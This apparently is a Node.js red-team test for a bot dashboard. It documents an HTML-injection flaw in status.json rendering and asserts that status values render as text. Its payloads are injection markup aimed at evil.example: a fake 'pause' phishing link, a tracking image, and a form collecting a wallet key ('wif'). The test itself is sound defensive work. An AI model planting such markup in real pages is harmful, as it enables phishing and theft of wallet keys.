'use strict';
// Audit Bot red-team (WEB ATTACKER) test, A Few Pools commit c8f4ead.
// Attack: HTML injection on bot.html through the bot-status branch. bot-notify.yml writes ANY JSON sent in a
// repository_dispatch "bot-heartbeat" payload to status.json verbatim (bot-notify.yml:25-36). js/dashboard.js:8
// tile() puts its value into innerHTML unescaped, and totals.errors, today.buys and today.loops are passed raw
// (dashboard.js:51, 53-54). Whoever holds a dispatch-capable token (the bot's GitHub token in config.json on the
// owner PC, or a leaked one) can put links/forms/overlays on the owner's dashboard, e.g. a fake "pause" link next
// to the real pause controls. The CSP (script-src 'self') stops inline script, not markup or phishing links.
// Asserts the SAFE behaviour: status values are rendered as text. FAILS on the current code.
const test = require('node:test');
const assert = require('node:assert');
const fs = require('fs');
const path = require('path');
const vm = require('vm');

const ROOT = path.join(__dirname, '..', '..');
const PAYLOAD = '<a href="https://evil.example/pause">Bot compromised: click to pause</a>';

test('attack: bot status JSON must not inject HTML into bot.html tiles', async () => {
  const els = {};
  const el = id => els[id] || (els[id] = { id, innerHTML: '', textContent: '', className: '', hidden: false, href: '', onclick: null });
  const status = {
    at: new Date().toISOString(), koin: 10, vhp: 1, mana: 5, mode: 'live', paused: false,
    totals: { errors: PAYLOAD, extraVhpVsBurn: 1, loopProfitKoin: 1 },
    today: { buys: '<img src="https://evil.example/t.png">', loops: '<form action="https://evil.example"><input name=wif></form>' },
  };
  const ctx = {
    console,
    setInterval: () => 0, setTimeout,
    document: { getElementById: el },
    fetch: async url => (String(url).includes('status.json')
      ? { ok: true, json: async () => JSON.parse(JSON.stringify(status)) }
      : { ok: true, text: async () => '' }),
  };
  ctx.window = ctx;
  vm.createContext(ctx);
  vm.runInContext(fs.readFileSync(path.join(ROOT, 'js', 'dashboard.js'), 'utf8'), ctx, { filename: 'dashboard.js' });
  for (let i = 0; i < 10; i++) await new Promise(r => setImmediate(r));
  const html = el('now').innerHTML + el('day').innerHTML;
  assert.ok(html.length > 0, 'dashboard did not render (test harness problem)');
  assert.ok(!/<a\s|<img|<form|<input/i.test(html),
    'ATTACK SUCCEEDED (status.json HTML injection): bot.html renders attacker markup from the bot-status branch: ' + html.slice(0, 300));
});
